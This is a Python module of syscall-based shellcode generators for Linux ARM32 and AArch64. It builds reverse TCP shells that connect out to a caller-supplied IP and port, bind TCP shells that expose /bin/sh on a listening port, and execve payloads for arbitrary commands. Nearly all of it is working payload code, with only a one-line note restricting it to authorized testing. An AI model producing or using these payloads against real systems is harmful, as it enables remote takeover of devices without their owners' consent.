"""
Linux ARM32 (A32) / AArch64 shellcode builders (syscall-based).

For authorized security testing only.
"""

from __future__ import annotations

import socket
import struct
from typing import Callable


def _validate_port(port: int) -> int:
    p = int(port)
    if p < 1 or p > 65535:
        raise ValueError(f"Port out of range: {port}")
    return p


def _validate_host(host: str) -> bytes:
    try:
        return socket.inet_aton(host)
    except OSError as exc:
        raise ValueError(f"Invalid IPv4 address: {host}") from exc


def _validate_command(command: str) -> bytes:
    if not isinstance(command, str) or not command:
        raise ValueError("Command must be a non-empty string")
    b = command.encode("utf-8")
    if b"\x00" in b:
        raise ValueError("Command cannot contain embedded NUL bytes")
    return b


def _a64_u32(sc: bytearray, insn: int) -> None:
    sc.extend(struct.pack("<I", insn & 0xFFFFFFFF))


def _a64_movz_w(rd: int, imm: int, hw: int = 0) -> int:
    assert 0 <= rd <= 31
    assert 0 <= imm <= 0xFFFF
    assert 0 <= hw <= 3
    return 0x52800000 | (hw << 21) | (imm << 5) | rd


def _a64_movk_w(rd: int, imm: int, hw: int) -> int:
    assert 0 <= rd <= 31
    assert 0 <= imm <= 0xFFFF
    assert 1 <= hw <= 3
    return 0x72800000 | (hw << 21) | (imm << 5) | rd


def _a64_movz_x(rd: int, imm: int, hw: int = 0) -> int:
    return _a64_movz_w(rd, imm, hw)


def _a64_movk_x(rd: int, imm: int, hw: int) -> int:
    return _a64_movk_w(rd, imm, hw)


def _a64_sub_sp_imm(imm: int) -> int:
    if imm <= 0 or imm % 16 != 0 or imm > 4096:
        raise ValueError(f"Invalid stack sub immediate: {imm}")
    imm12 = imm // 16
    return 0xD10003FF | (imm12 << 10)


def build_linux_aarch64_reverse_tcp(host: str, port: int) -> bytes:
    ip = _validate_host(host)
    p = _validate_port(port)
    sc = bytearray()
    e: Callable[[int], None] = lambda insn: _a64_u32(sc, insn)

    e(_a64_movz_x(0, 2))
    e(_a64_movz_x(1, 1))
    e(0xAA1F03E2)
    e(_a64_movz_x(8, 198))
    e(0xD4000001)
    e(0xAA0003F3)

    e(_a64_sub_sp_imm(16))
    p_be = struct.pack(">H", p)
    dword1 = 2 | (p_be[0] << 16) | (p_be[1] << 24)
    e(_a64_movz_w(10, dword1 & 0xFFFF))
    e(_a64_movk_w(10, (dword1 >> 16) & 0xFFFF, 1))
    e(0xB90003EA)

    ip_le = struct.unpack("<I", ip)[0]
    e(_a64_movz_w(11, ip_le & 0xFFFF))
    e(_a64_movk_w(11, (ip_le >> 16) & 0xFFFF, 1))
    e(0xB9000BEB)

    e(0xAA1303E0)
    e(0x910003E1)
    e(_a64_movz_x(2, 16))
    e(_a64_movz_x(8, 203))
    e(0xD4000001)

    for fd in (0, 1, 2):
        e(0xAA1303E0)
        e(_a64_movz_x(1, fd))
        e(0xAA1F03E2)
        e(_a64_movz_x(8, 24))
        e(0xD4000001)

    e(_a64_sub_sp_imm(32))
    e(0xAA1F03E2)
    e(0xF81F0FE2)
    e(_a64_movz_x(3, 0x622F))
    e(_a64_movk_x(3, 0x6E69, 1))
    e(_a64_movk_x(3, 0x732F, 2))
    e(_a64_movk_x(3, 0x68, 3))
    e(0xF81F0FE3)
    e(0x910003E0)
    e(0xF81F0FE2)
    e(0xF81F0FE0)
    e(0x910003E1)
    e(0xAA1F03E2)
    e(_a64_movz_x(8, 221))
    e(0xD4000001)

    return bytes(sc)


def build_linux_aarch64_bind_tcp(port: int) -> bytes:
    p = _validate_port(port)
    sc = bytearray()
    e: Callable[[int], None] = lambda insn: _a64_u32(sc, insn)

    e(_a64_movz_x(0, 2))
    e(_a64_movz_x(1, 1))
    e(0xAA1F03E2)
    e(_a64_movz_x(8, 198))
    e(0xD4000001)
    e(0xAA0003F3)

    e(_a64_sub_sp_imm(16))
    p_be = struct.pack(">H", p)
    dword1 = 2 | (p_be[0] << 16) | (p_be[1] << 24)
    e(_a64_movz_w(10, dword1 & 0xFFFF))
    e(_a64_movk_w(10, (dword1 >> 16) & 0xFFFF, 1))
    e(0xB90003EA)
    e(0xB9000BFF)

    e(0xAA1303E0)
    e(0x910003E1)
    e(_a64_movz_x(2, 16))
    e(_a64_movz_x(8, 200))
    e(0xD4000001)

    e(0xAA1303E0)
    e(0xAA1F03E2)
    e(_a64_movz_x(8, 201))
    e(0xD4000001)

    e(0xAA1303E0)
    e(0xAA1F03E2)
    e(0xAA1F03E3)
    e(_a64_movz_x(8, 202))
    e(0xD4000001)
    e(0xAA0003F4)

    for fd in (0, 1, 2):
        e(0xAA1403E0)
        e(_a64_movz_x(1, fd))
        e(0xAA1F03E2)
        e(_a64_movz_x(8, 24))
        e(0xD4000001)

    e(_a64_sub_sp_imm(32))
    e(0xAA1F03E2)
    e(0xF81F0FE2)
    e(_a64_movz_x(3, 0x622F))
    e(_a64_movk_x(3, 0x6E69, 1))
    e(_a64_movk_x(3, 0x732F, 2))
    e(_a64_movk_x(3, 0x68, 3))
    e(0xF81F0FE3)
    e(0x910003E0)
    e(0xF81F0FE2)
    e(0xF81F0FE0)
    e(0x910003E1)
    e(0xAA1F03E2)
    e(_a64_movz_x(8, 221))
    e(0xD4000001)

    return bytes(sc)


def build_linux_aarch64_execve(command: str) -> bytes:
    cmd = _validate_command(command) + b"\x00"
    while len(cmd) % 8 != 0:
        cmd += b"\x00"
    sc = bytearray()
    e: Callable[[int], None] = lambda insn: _a64_u32(sc, insn)

    e(_a64_sub_sp_imm(32))
    e(0xAA1F03E2)
    e(0xF81F0FE2)
    for i in range(len(cmd) - 8, -1, -8):
        chunk = cmd[i : i + 8]
        if len(chunk) < 8:
            chunk = chunk.ljust(8, b"\x00")
        val = struct.unpack("<Q", chunk)[0]
        e(_a64_movz_x(3, val & 0xFFFF))
        e(_a64_movk_x(3, (val >> 16) & 0xFFFF, 1))
        e(_a64_movk_x(3, (val >> 32) & 0xFFFF, 2))
        e(_a64_movk_x(3, (val >> 48) & 0xFFFF, 3))
        e(0xF81F0FE3)
    e(0x910003E0)
    e(0xF81F0FE2)
    e(0xF81F0FE0)
    e(0x910003E1)
    e(0xAA1F03E2)
    e(_a64_movz_x(8, 221))
    e(0xD4000001)

    return bytes(sc)


def _a32(sc: bytearray, insn: int) -> None:
    sc.extend(struct.pack("<I", insn & 0xFFFFFFFF))


def _a32_syscall(sc: bytearray, nr: int) -> None:
    _a32(sc, 0xE59F7000)
    _a32(sc, 0xEF000000)
    _a32(sc, nr & 0xFFFFFFFF)


def _arm32_execve_binsh(b: bytearray) -> None:
    sh = b"/bin/sh\x00"
    _a32(b, 0xE24DD020)
    for i, bt in enumerate(sh):
        _a32(b, 0xE3A02000 | bt)
        _a32(b, 0xE5CD2000 | i)
    _a32(b, 0xE1A0000D)
    _a32(b, 0xE24DD008)
    _a32(b, 0xE3A02000)
    _a32(b, 0xE58D2004)
    _a32(b, 0xE58D0000)
    _a32(b, 0xE1A0100D)
    _a32(b, 0xE3A02000)
    _a32_syscall(b, 11)


def build_linux_arm32_reverse_tcp(host: str, port: int) -> bytes:
    ip = _validate_host(host)
    p = _validate_port(port)
    p_be = struct.pack(">H", p)
    b = bytearray()

    _a32(b, 0xE3A00002)
    _a32(b, 0xE3A01001)
    _a32(b, 0xE3A02000)
    _a32_syscall(b, 281)
    _a32(b, 0xE1A06000)

    _a32(b, 0xE24DD010)
    _a32(b, 0xE3A02002)
    _a32(b, 0xE1CD20B0)
    _a32(b, 0xE3A03000 | p_be[0])
    _a32(b, 0xE5CD3002)
    _a32(b, 0xE3A03000 | p_be[1])
    _a32(b, 0xE5CD3003)
    for i in range(4):
        _a32(b, 0xE3A03000 | ip[i])
        _a32(b, 0xE5CD3004 | i)
    _a32(b, 0xE3A03000)
    _a32(b, 0xE58D3008)
    _a32(b, 0xE58D300C)

    _a32(b, 0xE1A00006)
    _a32(b, 0xE1A0100D)
    _a32(b, 0xE3A02010)
    _a32_syscall(b, 283)

    for fd in (0, 1, 2):
        _a32(b, 0xE1A00006)
        _a32(b, 0xE3A01000 | fd)
        _a32_syscall(b, 63)

    _arm32_execve_binsh(b)

    return bytes(b)


def build_linux_arm32_bind_tcp(port: int) -> bytes:
    p = _validate_port(port)
    p_be = struct.pack(">H", p)
    b = bytearray()

    _a32(b, 0xE3A00002)
    _a32(b, 0xE3A01001)
    _a32(b, 0xE3A02000)
    _a32_syscall(b, 281)
    _a32(b, 0xE1A07000)

    _a32(b, 0xE24DD010)
    _a32(b, 0xE3A02002)
    _a32(b, 0xE1CD20B0)
    _a32(b, 0xE3A03000 | p_be[0])
    _a32(b, 0xE5CD3002)
    _a32(b, 0xE3A03000 | p_be[1])
    _a32(b, 0xE5CD3003)
    for i in range(4):
        _a32(b, 0xE3A03000)
        _a32(b, 0xE5CD3004 | i)
    _a32(b, 0xE3A03000)
    _a32(b, 0xE58D3008)
    _a32(b, 0xE58D300C)

    _a32(b, 0xE1A00007)
    _a32(b, 0xE1A0100D)
    _a32(b, 0xE3A02010)
    _a32_syscall(b, 282)

    _a32(b, 0xE1A00007)
    _a32(b, 0xE3A01000)
    _a32_syscall(b, 284)

    _a32(b, 0xE1A00007)
    _a32(b, 0xE3A01000)
    _a32(b, 0xE3A02000)
    _a32_syscall(b, 285)
    _a32(b, 0xE1A06000)

    for fd in (0, 1, 2):
        _a32(b, 0xE1A00006)
        _a32(b, 0xE3A01000 | fd)
        _a32_syscall(b, 63)

    _arm32_execve_binsh(b)

    return bytes(b)


def build_linux_arm32_execve(command: str) -> bytes:
    cmd = _validate_command(command) + b"\x00"
    if len(cmd) > 128:
        raise ValueError("ARMv7 execve builder supports command length <= 127 bytes")
    b = bytearray()
    _a32(b, 0xE24DD080)
    for i, bt in enumerate(cmd):
        _a32(b, 0xE3A02000 | bt)
        _a32(b, 0xE5CD2000 | i)
    _a32(b, 0xE1A0000D)
    _a32(b, 0xE24DD008)
    _a32(b, 0xE3A02000)
    _a32(b, 0xE58D2004)
    _a32(b, 0xE58D0000)
    _a32(b, 0xE1A0100D)
    _a32(b, 0xE3A02000)
    _a32_syscall(b, 11)
    return bytes(b)
